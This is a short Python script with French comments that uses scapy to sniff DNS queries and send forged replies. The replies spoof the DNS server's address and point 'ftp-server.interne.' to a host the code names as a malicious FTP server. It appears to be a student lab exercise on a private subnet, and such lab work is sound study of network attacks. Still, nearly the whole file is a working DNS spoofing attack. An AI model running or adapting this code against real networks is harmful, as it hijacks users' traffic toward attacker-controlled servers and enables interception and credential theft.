from scapy.all import *


#Cette ligne ne recoit que les packets avec l'ip locale en destination.
#Donc non adapté à sniffer tous les packets qui passent, c'est pour ça que je ne reçois pas la requête... 
#--> server.bind(('0.0.0.0', 53))

#Solution : Utiliser option sniff() de scapy (quel BG ce scapy)

malicious_ftp_server_ip = "192.168.100.100"
dns_server_ip = "192.168.100.252"

def traiter_paquet(paquet):
    if paquet[DNS].qr == 0: #Ne traite que les queries, pour éviter boucle infinie
        paquet.show()
        ipclient = paquet[IP].src
        srcport = paquet[UDP].sport
        transactionid = paquet[DNS].id
        mac_adress = paquet[Ether].src
        question = paquet[DNS].qd

        answer = DNSRR(rrname="ftp-server.interne.", type="A", rdata="192.168.100.100")

        dns_response = Ether(dst = mac_adress) / IP(dst = ipclient, src = dns_server_ip) / UDP (dport = srcport, sport=53) / DNS(qr = 1, id = transactionid, an = answer, qd = question)
        sendp(dns_response)



sniff(filter="udp port 53", prn=traiter_paquet)#prn permet d'appeler une fonction à chaque capture de paquet